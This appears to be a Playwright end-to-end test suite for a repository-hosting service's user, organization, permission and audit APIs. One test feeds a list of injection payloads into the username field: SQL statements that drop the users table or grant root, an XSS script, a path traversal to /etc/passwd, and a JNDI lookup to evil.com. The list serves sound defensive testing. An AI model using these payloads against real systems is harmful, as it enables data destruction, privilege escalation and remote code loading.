const { test, expect } = require('@playwright/test');
const { execSync } = require('child_process');

// Test configuration
const BASE_URL = process.env.BASE_URL || 'http://localhost:8080';
const API_URL = process.env.API_URL || 'http://localhost:8080/api';

test.describe('Comprehensive User Management System Tests', () => {
  let rootUserCredentials = null;
  let adminUserCredentials = null;
  let testUsers = [];
  let testOrganizations = [];
  let testRepositories = [];

  test.beforeAll(async () => {
    // Ensure clean test environment
    try {
      execSync('make test-db-reset', { stdio: 'inherit' });
      // Wait for system initialization
      await new Promise(resolve => setTimeout(resolve, 2000));
    } catch (error) {
      console.warn('Could not reset test database:', error.message);
    }
  });

  test.describe('System Initialization and Root User', () => {
    test('should initialize system and create root user', async ({ request }) => {
      // Check system health
      const healthResponse = await request.get(`${API_URL}/health`);
      expect(healthResponse.ok()).toBeTruthy();

      // Check system initialization
      const initResponse = await request.get(`${API_URL}/health/init`);
      expect(initResponse.ok()).toBeTruthy();
      const initData = await initResponse.json();
      expect(initData.initialized).toBe(true);

      // Login as root user
      const loginResponse = await request.post(`${API_URL}/auth/login`, {
        data: {
          username: 'root',
          password: 'admin123'
        }
      });

      expect(loginResponse.ok()).toBeTruthy();
      const loginData = await loginResponse.json();
      rootUserCredentials = {
        token: loginData.token,
        user: loginData.user
      };
      expect(loginData.user.role).toBe('root');
    });

    test('should access system statistics as root', async ({ request }) => {
      if (!rootUserCredentials) {
        test.skip('Root user not available');
      }

      const response = await request.get(`${API_URL}/admin/statistics`, {
        headers: {
          'Authorization': `Bearer ${rootUserCredentials.token}`
        }
      });

      expect(response.ok()).toBeTruthy();
      const stats = await response.json();
      expect(stats).toHaveProperty('users');
      expect(stats).toHaveProperty('organizations');
      expect(stats).toHaveProperty('repositories');
    });
  });

  test.describe('User Lifecycle Management', () => {
    test('should create admin user', async ({ request }) => {
      if (!rootUserCredentials) {
        test.skip('Root user not available');
      }

      const adminData = {
        username: 'admin',
        email: 'admin@example.com',
        password: 'admin123',
        full_name: 'System Administrator',
        role: 'admin'
      };

      const response = await request.post(`${API_URL}/admin/users`, {
        headers: {
          'Authorization': `Bearer ${rootUserCredentials.token}`
        },
        data: adminData
      });

      expect(response.ok()).toBeTruthy();
      const createdUser = await response.json();
      testUsers.push(createdUser);
      expect(createdUser.role).toBe('admin');

      // Login as admin
      const loginResponse = await request.post(`${API_URL}/auth/login`, {
        data: {
          username: adminData.username,
          password: adminData.password
        }
      });

      expect(loginResponse.ok()).toBeTruthy();
      const loginData = await loginResponse.json();
      adminUserCredentials = {
        token: loginData.token,
        user: loginData.user
      };
    });

    test('should create multiple users with different roles', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      const usersData = [
        {
          username: 'developer1',
          email: 'dev1@example.com',
          password: 'dev123',
          full_name: 'Developer One',
          role: 'user',
          bio: 'Senior developer with 5 years experience'
        },
        {
          username: 'developer2',
          email: 'dev2@example.com',
          password: 'dev123',
          full_name: 'Developer Two',
          role: 'user',
          location: 'San Francisco, CA'
        },
        {
          username: 'maintainer1',
          email: 'maint1@example.com',
          password: 'maint123',
          full_name: 'Maintainer One',
          role: 'user'
        }
      ];

      for (const userData of usersData) {
        const response = await request.post(`${API_URL}/admin/users`, {
          headers: {
            'Authorization': `Bearer ${adminUserCredentials.token}`
          },
          data: userData
        });

        expect(response.ok()).toBeTruthy();
        const createdUser = await response.json();
        testUsers.push(createdUser);
        expect(createdUser.username).toBe(userData.username);
        expect(createdUser.email).toBe(userData.email);
      }
    });

    test('should search and filter users', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      // Search by username
      const searchResponse = await request.get(`${API_URL}/admin/users/search?q=developer`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(searchResponse.ok()).toBeTruthy();
      const searchResults = await searchResponse.json();
      expect(searchResults.users.length).toBeGreaterThanOrEqual(2);

      // Filter by role
      const filterResponse = await request.get(`${API_URL}/admin/users?role=user&limit=10`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(filterResponse.ok()).toBeTruthy();
      const filterResults = await filterResponse.json();
      expect(filterResults.users.every(u => u.role === 'user')).toBe(true);
    });

    test('should update user profiles and settings', async ({ request }) => {
      if (!testUsers.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const targetUser = testUsers.find(u => u.username === 'developer1');
      const updateData = {
        full_name: 'Senior Developer One',
        bio: 'Lead developer with 8 years experience in full-stack development',
        location: 'Seattle, WA',
        website: 'https://dev1.example.com'
      };

      const response = await request.put(`${API_URL}/admin/users/${targetUser.id}`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        },
        data: updateData
      });

      expect(response.ok()).toBeTruthy();
      const updatedUser = await response.json();
      expect(updatedUser.full_name).toBe(updateData.full_name);
      expect(updatedUser.bio).toBe(updateData.bio);
      expect(updatedUser.website).toBe(updateData.website);
    });

    test('should manage user status (activate/deactivate)', async ({ request }) => {
      if (!testUsers.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const targetUser = testUsers.find(u => u.username === 'developer2');

      // Deactivate user
      const deactivateResponse = await request.patch(`${API_URL}/admin/users/${targetUser.id}/status`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        },
        data: { status: 'inactive' }
      });

      expect(deactivateResponse.ok()).toBeTruthy();

      // Verify user cannot login
      const loginResponse = await request.post(`${API_URL}/auth/login`, {
        data: {
          username: 'developer2',
          password: 'dev123'
        }
      });

      expect(loginResponse.status()).toBe(401);

      // Reactivate user
      const activateResponse = await request.patch(`${API_URL}/admin/users/${targetUser.id}/status`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        },
        data: { status: 'active' }
      });

      expect(activateResponse.ok()).toBeTruthy();

      // Verify user can login again
      const retryLoginResponse = await request.post(`${API_URL}/auth/login`, {
        data: {
          username: 'developer2',
          password: 'dev123'
        }
      });

      expect(retryLoginResponse.ok()).toBeTruthy();
    });
  });

  test.describe('Organization Management Workflows', () => {
    test('should create organizations with different configurations', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      const organizationsData = [
        {
          name: 'engineering',
          display_name: 'Engineering Team',
          description: 'Main engineering organization',
          visibility: 'public',
          max_repositories: 50
        },
        {
          name: 'research',
          display_name: 'Research Division',
          description: 'Research and development organization',
          visibility: 'private',
          max_repositories: 20
        },
        {
          name: 'external',
          display_name: 'External Partners',
          description: 'Organization for external collaborators',
          visibility: 'private',
          max_repositories: 10
        }
      ];

      for (const orgData of organizationsData) {
        const response = await request.post(`${API_URL}/organizations`, {
          headers: {
            'Authorization': `Bearer ${adminUserCredentials.token}`
          },
          data: orgData
        });

        expect(response.ok()).toBeTruthy();
        const organization = await response.json();
        testOrganizations.push(organization);
        expect(organization.name).toBe(orgData.name);
        expect(organization.display_name).toBe(orgData.display_name);
      }
    });

    test('should manage organization memberships with different roles', async ({ request }) => {
      if (!testOrganizations.length || !testUsers.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const engineeringOrg = testOrganizations.find(o => o.name === 'engineering');
      const users = testUsers.filter(u => u.username.startsWith('developer'));

      // Add members with different roles
      const memberships = [
        { user: users[0], role: 'admin' },
        { user: users[1], role: 'maintainer' }
      ];

      for (const membership of memberships) {
        const inviteResponse = await request.post(`${API_URL}/organizations/${engineeringOrg.id}/invitations`, {
          headers: {
            'Authorization': `Bearer ${adminUserCredentials.token}`
          },
          data: {
            email: membership.user.email,
            role: membership.role
          }
        });

        expect(inviteResponse.ok()).toBeTruthy();

        // Add member directly (simulating invitation acceptance)
        const addMemberResponse = await request.post(`${API_URL}/organizations/${engineeringOrg.id}/members`, {
          headers: {
            'Authorization': `Bearer ${adminUserCredentials.token}`
          },
          data: {
            user_id: membership.user.id,
            role: membership.role
          }
        });

        expect(addMemberResponse.ok()).toBeTruthy();
      }

      // Verify members list
      const membersResponse = await request.get(`${API_URL}/organizations/${engineeringOrg.id}/members`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(membersResponse.ok()).toBeTruthy();
      const members = await membersResponse.json();
      expect(members.length).toBeGreaterThanOrEqual(2);
    });

    test('should manage organization settings and permissions', async ({ request }) => {
      if (!testOrganizations.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const researchOrg = testOrganizations.find(o => o.name === 'research');
      const updateData = {
        display_name: 'Research & Development Division',
        description: 'Advanced research and product development organization',
        default_repository_visibility: 'private',
        allow_members_create_repositories: true,
        require_two_factor_auth: true
      };

      const response = await request.put(`${API_URL}/organizations/${researchOrg.id}`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        },
        data: updateData
      });

      expect(response.ok()).toBeTruthy();
      const updatedOrg = await response.json();
      expect(updatedOrg.display_name).toBe(updateData.display_name);
      expect(updatedOrg.require_two_factor_auth).toBe(updateData.require_two_factor_auth);
    });
  });

  test.describe('Repository Management and Ownership', () => {
    test('should create repositories with different ownership models', async ({ request }) => {
      if (!testUsers.length || !testOrganizations.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const repositoriesData = [
        {
          name: 'personal-project',
          description: 'Personal development project',
          owner_type: 'user',
          owner_id: testUsers.find(u => u.username === 'developer1').id,
          visibility: 'public',
          initialize_with_readme: true
        },
        {
          name: 'team-backend',
          description: 'Team backend service',
          owner_type: 'organization',
          owner_id: testOrganizations.find(o => o.name === 'engineering').id,
          visibility: 'private',
          initialize_with_readme: true,
          gitignore_template: 'Node'
        },
        {
          name: 'research-ml',
          description: 'Machine learning research project',
          owner_type: 'organization',
          owner_id: testOrganizations.find(o => o.name === 'research').id,
          visibility: 'private',
          initialize_with_readme: true,
          license_template: 'MIT'
        }
      ];

      for (const repoData of repositoriesData) {
        const response = await request.post(`${API_URL}/repositories`, {
          headers: {
            'Authorization': `Bearer ${adminUserCredentials.token}`
          },
          data: repoData
        });

        expect(response.ok()).toBeTruthy();
        const repository = await response.json();
        testRepositories.push(repository);
        expect(repository.name).toBe(repoData.name);
        expect(repository.owner_type).toBe(repoData.owner_type);
      }
    });

    test('should transfer repository ownership between users and organizations', async ({ request }) => {
      if (!testRepositories.length || !testOrganizations.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const personalRepo = testRepositories.find(r => r.name === 'personal-project');
      const engineeringOrg = testOrganizations.find(o => o.name === 'engineering');

      // Transfer from user to organization
      const transferResponse = await request.put(`${API_URL}/repositories/${personalRepo.id}/transfer`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        },
        data: {
          owner_type: 'organization',
          owner_id: engineeringOrg.id
        }
      });

      expect(transferResponse.ok()).toBeTruthy();
      const transferredRepo = await transferResponse.json();
      expect(transferredRepo.owner_type).toBe('organization');
      expect(transferredRepo.owner_id).toBe(engineeringOrg.id);
    });

    test('should manage repository permissions and access control', async ({ request }) => {
      if (!testRepositories.length || !testUsers.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const teamRepo = testRepositories.find(r => r.name === 'team-backend');
      const developer = testUsers.find(u => u.username === 'developer1');

      // Check repository permissions
      const permissionsResponse = await request.get(`${API_URL}/repositories/${teamRepo.id}/permissions`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(permissionsResponse.ok()).toBeTruthy();
      const permissions = await permissionsResponse.json();
      expect(permissions).toHaveProperty('can_read');
      expect(permissions).toHaveProperty('can_write');
      expect(permissions).toHaveProperty('can_admin');
    });
  });

  test.describe('Permission Enforcement and Security', () => {
    test('should enforce role-based access control', async ({ request }) => {
      if (!testUsers.length) {
        test.skip('Test users not available');
      }

      const developer = testUsers.find(u => u.username === 'developer1');

      // Login as regular user
      const loginResponse = await request.post(`${API_URL}/auth/login`, {
        data: {
          username: developer.username,
          password: 'dev123'
        }
      });

      expect(loginResponse.ok()).toBeTruthy();
      const loginData = await loginResponse.json();
      const userToken = loginData.token;

      // Test admin endpoint access (should fail)
      const adminResponse = await request.get(`${API_URL}/admin/users`, {
        headers: {
          'Authorization': `Bearer ${userToken}`
        }
      });

      expect(adminResponse.status()).toBe(403);

      // Test system settings access (should fail)
      const systemResponse = await request.get(`${API_URL}/admin/configuration`, {
        headers: {
          'Authorization': `Bearer ${userToken}`
        }
      });

      expect(systemResponse.status()).toBe(403);
    });

    test('should enforce organization-specific permissions', async ({ request }) => {
      if (!testUsers.length || !testOrganizations.length) {
        test.skip('Prerequisites not met');
      }

      const nonMember = testUsers.find(u => u.username === 'maintainer1');
      const privateOrg = testOrganizations.find(o => o.name === 'research');

      // Login as non-member
      const loginResponse = await request.post(`${API_URL}/auth/login`, {
        data: {
          username: nonMember.username,
          password: 'maint123'
        }
      });

      expect(loginResponse.ok()).toBeTruthy();
      const loginData = await loginResponse.json();
      const userToken = loginData.token;

      // Try to access private organization (should fail)
      const orgResponse = await request.get(`${API_URL}/organizations/${privateOrg.id}`, {
        headers: {
          'Authorization': `Bearer ${userToken}`
        }
      });

      expect(orgResponse.status()).toBe(403);

      // Try to manage organization (should fail)
      const manageResponse = await request.delete(`${API_URL}/organizations/${privateOrg.id}`, {
        headers: {
          'Authorization': `Bearer ${userToken}`
        }
      });

      expect(manageResponse.status()).toBe(403);
    });

    test('should validate input and prevent injection attacks', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      // Test SQL injection attempts
      const maliciousInputs = [
        "'; DROP TABLE users; --",
        "<script>alert('xss')</script>",
        "'; UPDATE users SET role='root' WHERE id=1; --",
        "../../../etc/passwd",
        "${jndi:ldap://evil.com/a}"
      ];

      for (const maliciousInput of maliciousInputs) {
        const response = await request.post(`${API_URL}/admin/users`, {
          headers: {
            'Authorization': `Bearer ${adminUserCredentials.token}`
          },
          data: {
            username: maliciousInput,
            email: 'test@example.com',
            password: 'password123',
            role: 'user'
          }
        });

        // Should fail validation or be sanitized
        expect(response.status()).not.toBe(200);
      }
    });
  });

  test.describe('Audit Logging and Monitoring', () => {
    test('should log all administrative actions', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      // Perform various admin actions to generate audit logs
      await request.get(`${API_URL}/admin/users`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      // Check audit logs
      const auditResponse = await request.get(`${API_URL}/admin/audit`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(auditResponse.ok()).toBeTruthy();
      const auditLogs = await auditResponse.json();
      expect(Array.isArray(auditLogs)).toBeTruthy();
      expect(auditLogs.length).toBeGreaterThan(0);

      // Verify log structure
      const log = auditLogs[0];
      expect(log).toHaveProperty('action');
      expect(log).toHaveProperty('user_id');
      expect(log).toHaveProperty('timestamp');
      expect(log).toHaveProperty('ip_address');
    });

    test('should track user activity and sessions', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      const activityResponse = await request.get(`${API_URL}/admin/activity/users`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(activityResponse.ok()).toBeTruthy();
      const activity = await activityResponse.json();
      expect(Array.isArray(activity)).toBeTruthy();
    });

    test('should provide system health metrics', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      const healthResponse = await request.get(`${API_URL}/admin/health`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(healthResponse.ok()).toBeTruthy();
      const health = await healthResponse.json();
      expect(health).toHaveProperty('database');
      expect(health).toHaveProperty('memory');
      expect(health).toHaveProperty('disk');
    });
  });

  test.describe('Bulk Operations and Data Management', () => {
    test('should perform bulk user operations', async ({ request }) => {
      if (!testUsers.length || !adminUserCredentials) {
        test.skip('Prerequisites not met');
      }

      const userIds = testUsers.slice(0, 2).map(u => u.id);
      const bulkData = {
        action: 'update_status',
        user_ids: userIds,
        status: 'inactive'
      };

      const response = await request.post(`${API_URL}/admin/users/bulk`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        },
        data: bulkData
      });

      expect(response.ok()).toBeTruthy();
      const result = await response.json();
      expect(result.updated_count).toBe(userIds.length);
    });

    test('should export and import user data', async ({ request }) => {
      if (!adminUserCredentials) {
        test.skip('Admin user not available');
      }

      // Export users
      const exportResponse = await request.get(`${API_URL}/admin/users/export`, {
        headers: {
          'Authorization': `Bearer ${adminUserCredentials.token}`
        }
      });

      expect(exportResponse.ok()).toBeTruthy();
      const exportData = await exportResponse.json();
      expect(Array.isArray(exportData.users)).toBeTruthy();
      expect(exportData.users.length).toBeGreaterThan(0);
    });
  });

  test.afterAll(async () => {
    // Cleanup test data
    console.log('Test completed. Created:');
    console.log(`- ${testUsers.length} users`);
    console.log(`- ${testOrganizations.length} organizations`);
    console.log(`- ${testRepositories.length} repositories`);
  });
});